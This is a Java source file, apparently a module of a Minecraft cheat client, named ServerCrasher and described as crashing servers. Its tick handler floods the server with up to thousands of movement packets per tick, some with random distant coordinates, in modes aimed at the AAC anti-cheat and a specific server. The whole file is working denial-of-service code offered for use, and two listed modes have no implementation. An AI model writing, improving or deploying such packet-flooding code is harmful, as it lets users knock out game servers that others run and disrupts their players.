package com.fucker.fuckersense.module.misc;

import com.fucker.fuckersense.event.EventTick;
import com.fucker.fuckersense.event.EventTarget;
import com.fucker.fuckersense.module.Category;
import com.fucker.fuckersense.module.Module;
import com.fucker.fuckersense.module.Setting;
import com.fucker.fuckersense.util.Timer;
import net.minecraft.network.packet.c2s.play.PlayerMoveC2SPacket;
import net.minecraft.util.math.Vec3d;

public class ServerCrasher extends Module {

    private final Setting<String> mode = new Setting<>("Mode", "Crash mode", "AAC", new String[]{"AAC", "AACOld", "Book", "Sign", "布吉岛"});
    private final Setting<Integer> packets = new Setting<>("Packets", "Packets per tick", 1000, 100, 10000);

    private final Timer timer = new Timer();

    public ServerCrasher() {
        super("ServerCrasher", "Crashes servers (use with caution)", Category.MISC);
        addSetting(mode);
        addSetting(packets);
    }

    @EventTarget
    public void onTick(EventTick event) {
        if (mc.player == null || mc.getNetworkHandler() == null) return;

        switch (mode.getValue()) {
            case "AAC" -> {
                for (int i = 0; i < packets.getValue(); i++) {
                    mc.player.networkHandler.sendPacket(new PlayerMoveC2SPacket.PositionAndOnGround(
                            mc.player.getX() + (Math.random() - 0.5) * 1000, mc.player.getY() + (Math.random() - 0.5) * 1000, mc.player.getZ() + (Math.random() - 0.5) * 1000, false, false));
                }
            }
            case "AACOld" -> {
                for (int i = 0; i < packets.getValue(); i++) {
                    mc.player.networkHandler.sendPacket(new PlayerMoveC2SPacket.OnGroundOnly(false, false));
                }
            }
            case "布吉岛" -> {
                // 布吉岛 crash attempt - packet spam
                for (int i = 0; i < 100; i++) {
                    mc.player.networkHandler.sendPacket(new PlayerMoveC2SPacket.LookAndOnGround(
                            mc.player.getYaw(), mc.player.getPitch(), mc.player.isOnGround(), false));
                }
            }
        }
    }
}
